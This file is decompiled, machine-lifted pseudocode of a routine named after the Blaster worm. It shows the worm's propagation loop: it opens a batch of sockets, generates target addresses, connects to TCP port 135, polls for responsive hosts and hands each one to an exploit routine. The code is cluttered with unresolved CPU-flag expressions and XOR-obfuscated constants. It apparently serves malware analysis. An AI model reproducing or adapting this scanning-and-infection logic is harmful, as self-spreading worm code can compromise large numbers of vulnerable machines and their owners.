extern char g_2331f0;
extern char g_235380;
extern unsigned int g_275b3e;
extern unsigned int g_275b7d;
extern unsigned int g_275b9c;
extern unsigned int g_275ba4;
extern unsigned int g_275bb0;
extern void* g_275bb4;
extern unsigned int g_275bfb;
extern struct_0 *g_275bff;

void VM_1()
{
    int tmp_68;  // tmp #68
    int tmp_200;  // tmp #200
    char v0;  // [bp-0x1d0]
    int tmp_20;  // tmp #20
    int tmp_177;  // tmp #177
    int tmp_387;  // tmp #387
    int tmp_172;  // tmp #172
    unsigned int v1;  // [bp-0x1b0]
    char v2;  // [bp-0x180]
    char v3;  // [bp-0x6c]
    char v4;  // [bp-0x4]
    unsigned int v9;  // eax
    unsigned int v10;  // esi
    unsigned int v11;  // d
    unsigned int v12;  // id
    unsigned int v13;  // ac
    unsigned int v17;  // d
    unsigned int v18;  // id
    unsigned int v19;  // ac
    unsigned int v20;  // d
    unsigned int v21;  // id
    unsigned int v22;  // ac
    unsigned int v26;  // eax
    unsigned int v27;  // esi
    unsigned int v28;  // d
    unsigned int v29;  // id
    unsigned int v30;  // ac
    unsigned int v31;  // d
    unsigned int v32;  // id
    unsigned int v33;  // ac
    unsigned int v34;  // d
    unsigned int v35;  // id
    unsigned int v36;  // ac
    unsigned int v37;  // eax
    unsigned int v38;  // d
    unsigned int v39;  // id
    unsigned int v40;  // ac
    unsigned int v44;  // eax
    unsigned int v48;  // esi
    unsigned int v49;  // d
    unsigned int v50;  // id
    unsigned int v51;  // ac

    memset(&v3, NULL, 0x10);
    htons(135);
    g_275b9c = 2097734;
    g_275bb4 = 0;
    do
    {
        v9 = socket(2, 1, 0);
        v1 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | (g_275b9c >> 10 == 1 ? -1 : 1) & 0x400 | (g_275b9c >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (g_275b9c >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        g_275bff = &v0;
        g_275b7d = &v4;
        g_275bb0 = v9;
        tmp_20 = g_275bff->field_20;
        *((unsigned int *)(g_275bb4 * 4 + g_275b7d - 88)) = g_275bb0;
        g_275b9c = [D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x275bb0<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) | 514 | (tmp_20 >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_20 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_20 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x275bb0<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) & 64))
            goto LABEL_4e6f6e653232393931303630;
        v10 = g_275bb4;
        v11 = (g_275b9c >> 10 == 1 ? -1 : 1);
        v12 = (g_275b9c >> 21 == 1 ? 1 : 0);
        v13 = (g_275b9c >> 18 == 1 ? 1 : 0);
        ioctlsocket(g_275bb0, 2147772030, g_275b7d - 388);
        tmp_200 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v11 & 0x400 | v12 * 0x200000 & 0x200000 | v13 * 0x40000 & 0x40000;
        tmp_68 = (char)(([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v11 & 0x400 | v12 * 0x200000 & 0x200000 | v13 * 0x40000 & 0x40000) >> 10 & 1);
        g_275bb4 = g_275bb4 + 1;
        g_275b9c = [D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_68 ? -1 : 1) & 0x400 | (tmp_200 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_200 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_68 ? -1 : 1) & 0x400 | (tmp_200 >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (tmp_200 >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (tmp_68 ? -1 : 1) & 0x400 | (tmp_200 >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (tmp_200 >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
    g_275b9c = 582 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v11 & 0x400 | v12 << 21 & 0x200000 | v13 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_200 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_200 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    g_275bb4 = 0;
    do
    {
        v17 = (g_275b9c >> 10 == 1 ? -1 : 1);
        v18 = (g_275b9c >> 21 == 1 ? 1 : 0);
        v19 = (g_275b9c >> 18 == 1 ? 1 : 0);
        blaster_increment_ip();
        tmp_177 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v17 & 0x400 | v18 * 0x200000 & 0x200000 | v19 * 0x40000 & 0x40000;
        v20 = (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v17 & 0x400 | v18 << 21 & 0x200000 | v19 << 18 & 0x40000) >> 10 == 1 ? -1 : 1);
        v21 = (tmp_177 >> 21 == 1 ? 1 : 0);
        v22 = (tmp_177 >> 18 == 1 ? 1 : 0);
        sprintf(&g_235380, &g_2331f0);
        tmp_387 = 518 | v20 & 0x400 | v21 * 0x200000 & 0x200000 | v22 * 0x40000 & 0x40000;
        v26 = inet_addr(&g_235380);
        g_275bb0 = v26;
        g_275b7d = &v4;
        g_275b9c = [D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x275bb0<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) | 514 | ((518 | v20 & 0x400 | v21 << 21 & 0x200000 | v22 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_387 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_387 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x275bb0<32>, size=4, endness=Iend_LE), 0xffffffff<32>, 0x0<32>) & 64))
            goto LABEL_4e6f6e653232393931303630;
        v27 = g_275bb4;
        v28 = (g_275b9c >> 10 == 1 ? -1 : 1);
        v29 = (g_275b9c >> 21 == 1 ? 1 : 0);
        v30 = (g_275b9c >> 18 == 1 ? 1 : 0);
        connect(*((int *)(g_275bb4 * 4 + g_275b7d - 88)), g_275b7d - 104, 16);
        g_275bb4 = g_275bb4 + 1;
        g_275b9c = [D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
    v31 = (g_275b9c >> 10 == 1 ? -1 : 1);
    v32 = (g_275b9c >> 21 == 1 ? 1 : 0);
    v33 = (g_275b9c >> 18 == 1 ? 1 : 0);
    Sleep(1800);
    g_275b7d = &v4;
    g_275b9c = 582 | v31 & 0x400 | v32 * 0x200000 & 0x200000 | v33 * 0x40000 & 0x40000;
    g_275bb4 = 0;
    do
    {
        g_275ba4 = *((int *)(g_275bb4 * 4 + g_275b7d - 88));
        g_275b3e = g_275b7d + 549481641;
        g_275bfb = g_275b3e - 549482041 ^ 394194743;
        v34 = (g_275b9c >> 10 == 1 ? -1 : 1);
        v35 = (g_275b9c >> 21 == 1 ? 1 : 0);
        v36 = (g_275b9c >> 18 == 1 ? 1 : 0);
        v37 = select(0, NULL, g_275b7d - 368, NULL, g_275bfb ^ 394194743);
        g_275bb0 = v37;
        g_275b7d = &v4;
        g_275b9c = [D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x275bb0<32>, size=4, endness=Iend_LE), 0x1<32>, 0x0<32>) | 514 | v34 & 0x400 | v35 * 0x200000 & 0x200000 | v36 * 0x40000 & 0x40000;
        if (((char)[D] x86g_calculate_eflags_all(0x6<32>, Load(addr=0x275bb0<32>, size=4, endness=Iend_LE), 0x1<32>, 0x0<32>) & 64))
        {
            v38 = (g_275b9c >> 10 == 1 ? -1 : 1);
            v39 = (g_275b9c >> 21 == 1 ? 1 : 0);
            v40 = (g_275b9c >> 18 == 1 ? 1 : 0);
            getpeername(g_275ba4, g_275b7d - 384, g_275b7d - 392);
            tmp_172 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v38 & 0x400 | v39 * 0x200000 & 0x200000 | v40 * 0x40000 & 0x40000;
            v44 = inet_ntoa(*((int *)&v2));
            v1 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v38 & 0x400 | v39 << 21 & 0x200000 | v40 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (tmp_172 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (tmp_172 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
            g_275bff = &v0;
            g_275bb0 = v44;
            blaster_exploit_target(g_275ba4, g_275bb0);
            v1 = [D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | (g_275bff->field_20 >> 10 == 1 ? -1 : 1) & 0x400 | (g_275bff->field_20 >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (g_275bff->field_20 >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
            g_275bff = &v0;
            g_275b3e = g_275bb4 + 549482041;
            g_275bfb = g_275b3e - 549482041 ^ 394194743;
            g_275bb4 = g_275bfb ^ 394194743;
            g_275b9c = g_275bff->field_20;
        }
        v48 = g_275bb4;
        v49 = (g_275b9c >> 10 == 1 ? -1 : 1);
        v50 = (g_275b9c >> 21 == 1 ? 1 : 0);
        v51 = (g_275b9c >> 18 == 1 ? 1 : 0);
        closesocket(g_275ba4);
        g_275b7d = &v4;
        g_275bb4 = g_275bb4 + 1;
        g_275b9c = [D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) * 0x200000 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v49 & 0x400 | v50 << 21 & 0x200000 | v51 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) * 0x40000 & 0x40000;
    } while ((([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 128) >> 7 != (([D] x86g_calculate_eflags_all(0x6<32>, Add(esi<4>, 0x1<32>), 0x14<32>, 0x0<32>) | 514 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 10 == 1 ? -1 : 1) & 0x400 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 21 == 1 ? 1 : 0) << 21 & 0x200000 | (([D] x86g_calculate_eflags_all(0x0<32>, cc_dep1<4>, 0x0<32>, 0x0<32>) | 514 | v28 & 0x400 | v29 << 21 & 0x200000 | v30 << 18 & 0x40000) >> 18 == 1 ? 1 : 0) << 18 & 0x40000) & 0x800) >> 11);
LABEL_4e6f6e653232393931303630:
    return;
}
